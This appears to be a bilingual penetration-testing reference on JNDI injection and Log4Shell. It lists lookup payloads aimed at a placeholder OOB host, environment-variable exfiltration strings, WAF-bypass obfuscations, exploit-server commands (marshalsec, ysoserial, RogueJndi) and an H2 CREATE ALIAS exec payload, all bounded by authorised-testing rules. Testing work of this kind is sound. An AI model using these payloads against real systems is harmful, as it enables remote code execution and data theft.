# jndi-injection

# JNDI Injection

## 0. 先判：DNS 命中 ≠ RCE / 安全边界

| 现象 | 算成 | 不算 |
|---|---|---|
| DNS/HTTP OOB 命中 | JNDI lookup 被触发 | 未执行代码 |
| 版本号带出 | 确认 lookup | RCE |
| marker `echo JNDI_OK` | RCE | 只 DNS |
| LDAP 返回 serialized gadget 并执行 | RCE | 只返回对象 |
| BeanFactory/EL 执行 marker | RCE | 只加载类 |
| 只报错/只连接 | 线索 | 不算 |

**安全边界：** 只用自己的 OOB/测试应用；先 DNS，再 `echo JNDI_OK` marker；**不反弹 shell、不写 webshell/内存马、不 exfil 云密钥/真实环境变量、不拿真实用户数据、不做 DoS**；远程 class/jar 只用自己测试的 marker 类；默认 key/漏洞只在授权测试环境用。  
**证据：** OOB 日志 + marker 输出 + 类加载/堆栈；不贴真实密钥。  
**假点：** DNS 命中来自 WAF/别的组件；JNDI 被 JDK 拦；无 gadget/BeanFactory；只报错。

## 1. CORE MECHANISM

JNDI (Java Naming and Directory Interface) provides a unified API for looking up objects from naming/directory services (RMI, LDAP, DNS, CORBA).

**Vulnerability**: when `InitialContext.lookup(USER_INPUT)` receives an user-controlled URL, the JVM connects to the your OOB server and loads/executes arbitrary code.

```java
// Vulnerable code pattern:
String name = request.getParameter("resource");
Context ctx = new InitialContext();
Object obj = ctx.lookup(name);  // name = "ldap://your-oob.example/Exploit"
```

---

## 2. ATTACK VECTORS

### RMI (Remote Method Invocation)

```
rmi://your-oob.example:1099/Exploit
```

Attacker runs an RMI server returning a `Reference` object pointing to a remote class:
```java
// Attacker's RMI server returns:
Reference ref = new Reference("Exploit", "Exploit", "http://your-oob.example/");
// JVM downloads http://your-oob.example/Exploit.class and instantiates it
```

### LDAP

```
ldap://your-oob.example:1389/cn=Exploit
```

Attacker runs an LDAP server returning entries with `javaCodeBase`, `javaFactory`, or serialized object attributes.

LDAP is preferred over RMI because LDAP restrictions were added later (JDK 8u191 vs 8u121 for RMI).

### DNS (detection only)

```
dns://your-oob.example/lookup-name
```

Useful for confirming JNDI injection without RCE — triggers DNS query to your OOB authoritative NS.

---

## 3. JDK VERSION CONSTRAINTS AND BYPASS

| JDK Version | RMI Remote Class | LDAP Remote Class | Bypass |
|---|---|---|---|
| < 8u121 | YES | YES | Direct class loading |
| 8u121 – 8u190 | NO (`trustURLCodebase=false`) | YES | Use LDAP vector |
| >= 8u191 | NO | NO | Return serialized gadget object via LDAP |
| >= 8u191 (alternative) | NO | NO | `BeanFactory` + EL injection |

### Post-8u191 Bypass: LDAP → Serialized Gadget

Instead of returning a remote class URL, the your OOB LDAP server returns a **serialized Java object** in the `javaSerializedData` attribute. The JVM deserializes it locally — if a gadget chain (e.g., CommonsCollections) is on the classpath, RCE is achieved.

```bash
# ysoserial JRMPListener approach:
java -cp ysoserial.jar ysoserial.exploit.JRMPListener 1099 CommonsCollections1 "echo JNDI_OK"
# Then JNDI lookup points to: rmi://your-oob.example:1099/whatever
```

### Post-8u191 Bypass: BeanFactory + EL

When Tomcat's `BeanFactory` is on the classpath, the LDAP response can reference it as a factory with EL expressions:

```
javaClassName: javax.el.ELProcessor
javaFactory: org.apache.naming.factory.BeanFactory
forceString: x=eval
x: Runtime.getRuntime().exec("echo JNDI_OK")
```

### 3.1 JDK 17/21 与本地 gadget

- JDK 8u191+/17/21 默认关闭远程 codebase；`com.sun.jndi.ldap.object.trustURLCodebase=false`、RMI 同理。  
- 仍可打：LDAP `javaSerializedData` 返回**本地 gadget**（classpath 有 CC/CB/Spring 等）；Tomcat `BeanFactory` + EL；JNDI + 反序列化链。  
- JEP 290 filter 可能拦 serialized gadget；需目标 classpath/过滤器分析。  
- 只传 marker 类/gadget，不加载远程恶意 jar；远程 classbase 只在自有测试环境。

---

## 4. TOOLING

### marshalsec — JNDI Reference Server

```bash
# Start LDAP server serving a remote class:
java -cp marshalsec.jar marshalsec.jndi.LDAPRefServer "http://your-oob.example/#Exploit" 1389

# Start RMI server:
java -cp marshalsec.jar marshalsec.jndi.RMIRefServer "http://your-oob.example/#Exploit" 1099

# The #Exploit refers to Exploit.class hosted at http://your-oob.example/Exploit.class
```

### JNDI-Injection-Exploit (all-in-one)

```bash
java -jar JNDI-Injection-Exploit.jar -C "echo JNDI_OK" -A your-oob-ip
# Automatically starts RMI + LDAP servers with multiple bypass strategies
```

### Rogue JNDI

```bash
java -jar RogueJndi.jar --command "echo JNDI_OK" --hostname your-oob.example
# Provides RMI, LDAP, and HTTP servers with auto-generated payloads
```

---

## 5. LOG4J2 — CVE-2021-44228 (LOG4SHELL)

### Mechanism

Log4j2 supports **Lookups** — expressions like `${...}` that are evaluated in log messages. The `jndi` lookup triggers `InitialContext.lookup()`:

```
${jndi:ldap://your-oob.example/x}
```

**Any logged string** containing this pattern triggers the vulnerability — User-Agent, form fields, HTTP headers, URL paths, error messages.

### Detection Payloads

```text
${jndi:ldap://TOKEN.your-oob.example/a}
${jndi:dns://TOKEN.your-oob.example}
${jndi:rmi://TOKEN.your-oob.example/a}

# Exfiltrate environment info via DNS:
${jndi:ldap://${sys:java.version}.TOKEN.your-oob.example}
${jndi:ldap://${env:JNDI_TEST}.TOKEN.your-oob.example}
${jndi:ldap://${hostName}.TOKEN.your-oob.example}
```

### WAF Bypass Variants

Log4j2's lookup parser is very flexible:

```text
${${lower:j}ndi:ldap://your-oob.example/x}
${${upper:j}${upper:n}${upper:d}i:ldap://your-oob.example/x}
${${::-j}${::-n}${::-d}${::-i}:ldap://your-oob.example/x}
${j${::-n}di:ldap://your-oob.example/x}
${jndi:l${lower:D}ap://your-oob.example/x}
${${env:NaN:-j}ndi${env:NaN:-:}ldap://your-oob.example/x}
```

### Split-Log Bypass (Advanced)

When WAF detects paired `${jndi:...}` in a single request, split across two log entries:

```text
# Request 1 (logged first):
X-Custom: ${jndi:ldap://your-oob.example/
# Request 2 (logged second):
X-Custom: exploit}
```

If the application concatenates log entries before re-processing (e.g., aggregation pipelines), the combined `${jndi:ldap://your-oob.example/exploit}` triggers.

### Real-World Case: Solr Log4Shell

```bash
# Confirm via DNSLog — Solr admin cores API:
GET /solr/admin/cores?action=${jndi:ldap://${sys:java.version}.TOKEN.your-oob.example}
# DNS hit with Java version = confirmed Log4Shell in Solr
```

### Injection Points to Test

```text
User-Agent          X-Forwarded-For       Referer
Accept-Language     X-Api-Version         Authorization
Cookie values       URL path segments     POST body fields
Search queries      File upload names     Form field names
GraphQL variables   SOAP/XML elements     JSON values
```

### Affected Versions

- Log4j2 2.0-beta9 through 2.14.1
- Fixed in 2.15.0 (partial), fully fixed in 2.17.0
- Log4j 1.x is NOT affected (different lookup mechanism)

### 5.1 Log4j 版本 / 补丁边界

| 版本 | 状态 |
|---|---|
| 2.0-beta9–2.14.1 | CVE-2021-44228 |
| 2.15.0 | 部分修复；CVE-2021-45046 |
| 2.16.0 | 默认禁用 JNDI/消息 lookup；CVE-2021-45105 DoS |
| 2.17.0 | 修 45105 |
| 2.17.1 | 修 CVE-2021-44832（JDBC Appender） |
| 1.x | 不受 Log4Shell；JMSAppender/SocketServer 另论 |

> 只做 DNS/marker 验证；不 exfil 云密钥/真实环境变量；不拿 WAF 绕过打生产。

---

## 6. OTHER JNDI SINKS (BEYOND LOG4J)

| Product / Framework | Sink |
|---|---|
| Spring Framework | `JndiTemplate.lookup()` |
| Apache Solr | Config API, VelocityResponseWriter |
| Apache Druid | Various config endpoints |
| VMware vCenter | Multiple endpoints |
| H2 Database Console | JNDI connection string |
| Fastjson | `@type` + `JdbcRowSetImpl.setDataSourceName()` |

### 6.1 Fastjson / Jackson / Spring JNDI

- **Fastjson：** `@type` 指向 `JdbcRowSetImpl` + `dataSourceName` 为 LDAP/RMI；autoType 版本敏感。先用 DNS 探，不直接 JNDI RCE。
- **Jackson：** `enableDefaultTyping`/`@class` 可控类型；JNDI gadget 只在 OOB/marker 验证。
- **Spring：** `JndiTemplate.lookup()`、`JndiObjectFactoryBean`；配置注入面。
- **Log4j 1.x：** JMSAppender/SocketServer 另论，不是 Log4Shell；只作了解。
- 只用自己的 OOB/测试类；不加载远程 jar、不 exfil 环境密钥。

### H2 Console：JDBC URL / CREATE ALIAS

认：Spring Boot 或管理台出现 `/h2-console`；登录表能填 JDBC URL；`web-allow-others` 开了（外网能打开）。**没看到这个页不要找。**

打：

1. JDBC URL 填 `ldap://协作域/Exploit` 或 `javax.naming.InitialContext`（BeanFactory + EL，JDK ≥ 8u191 常用）。LDAP 侧用上面 §3 的 `javaClassName=javax.el.ELProcessor` + `BeanFactory`。
2. 能进 SQL 页再打：

```sql
CREATE ALIAS EXEC AS 'String shellexec(String cmd) throws java.io.IOException { Runtime.getRuntime().exec("echo JNDI_OK"); return "ok"; }';
CALL EXEC('JNDI_OK');
```

算成：命令跑起来（DNS 打到 JNDI 只算确认 lookup，还要跟到 exec 或 gadget）。只打开了控制台、连不上库 → 没成。

假点：只本机 `localhost` 能开；JDBC URL 写死、改不了；`CREATE ALIAS` 被禁。这枪偏窄，**不进短表**；见了再打开本段。

---

## 7. TESTING METHODOLOGY

```
Suspected JNDI injection point?
├── Send DNS-only probe: ${jndi:dns://TOKEN.your-oob.example}
│   └── DNS hit? → Confirmed JNDI evaluation
│
├── Determine JDK version:
│   └── ${jndi:ldap://${sys:java.version}.TOKEN.your-oob.example}
│
├── JDK < 8u191?
│   ├── Start marshalsec LDAP server with remote class
│   └── ${jndi:ldap://your-oob.example:1389/Exploit} → direct RCE
│
├── JDK >= 8u191?
│   ├── LDAP → serialized gadget (need gadget chain on classpath)
│   ├── BeanFactory + EL (need Tomcat on classpath)
│   └── JRMPListener via ysoserial
│
└── WAF blocking ${jndi:...}?
    └── Try obfuscation: ${${lower:j}ndi:...}
```

---

## 8. QUICK REFERENCE

```text
# Safe confirmation (DNS only):
${jndi:dns://TOKEN.your-oob.example}

# LDAP RCE (JDK < 8u191):
${jndi:ldap://your-oob.example:1389/Exploit}

# Version exfiltration:
${jndi:ldap://${sys:java.version}.TOKEN.your-oob.example}

# Log4Shell with WAF bypass:
${${lower:j}ndi:${lower:l}dap://ATTACKER/x}

# Start LDAP reference server:
java -cp marshalsec.jar marshalsec.jndi.LDAPRefServer "http://your-oob.example/#Exploit" 1389

# Post-8u191 — ysoserial JRMP:
java -cp ysoserial.jar ysoserial.exploit.JRMPListener 1099 CommonsCollections1 "echo JNDI_OK"

## 9. 证据 / 假点 / 红线

| 算成 | 不算 |
|---|---|
| DNS/HTTP OOB 命中 | 只 lookup |
| marker/gadget 执行 | 只版本/报错 |
| LDAP serialized gadget 执行 | 只返回对象 |
| BeanFactory/EL 执行 marker | 只加载类 |
| 只连接/403 | 不算 |

**红线：** 只用自己的 OOB/测试应用；先 DNS 再 marker；不反弹 shell、不写 webshell/内存马、不 exfil 云密钥/真实环境变量、不拿真实用户数据、不做 DoS；远程 class/jar 只用自己 marker 类；默认 key/漏洞只在授权测试环境用。  
**报告：** 只认 `vuln-report-format`；写清 lookup 入口、OOB、marker/gadget 证据；只 DNS 不写 RCE。
```
